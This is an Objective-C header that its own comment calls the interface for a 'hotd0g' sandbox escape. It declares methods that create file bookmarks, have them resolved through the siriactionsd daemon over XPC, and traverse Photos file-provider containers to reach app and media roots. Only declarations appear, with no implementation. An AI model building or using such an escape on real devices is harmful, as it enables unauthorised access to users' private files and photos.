//
//  Hotd0gBridge.h
//  l0wra1nCoreObjC
//
//  Objective-C interface for hotd0g sandbox escape
//

#import <Foundation/Foundation.h>
#import <XPC/XPC.h>

@protocol VCVoiceShortcutManagerAccessWrapper
- (void)resolveBookmarkData:(NSData *)bookmarkData completion:(void (^)(NSData * _Nullable result, NSError * _Nullable error))completion;
@end

@interface Hotd0gBridgeObjC : NSObject
+ (NSData*)createBookmarkForPath:(NSString*)path error:(NSError**)error;
+ (BOOL)resolveBookmarkViaSiriactionsd:(NSData*)bookmarkData
                    completion:(void(^)(NSData* _Nullable result, NSError* _Nullable error))completion;
+ (BOOL)traversePhotosFileProviderWithBookmark:(NSData*)bookmarkData
                                containersRoot:(NSURL* _Nullable*)containersRoot
                                        mediaRoot:(NSURL* _Nullable*)mediaRoot
                                      libraryRoot:(NSURL* _Nullable*)libraryRoot
                                          error:(NSError**)error;
@end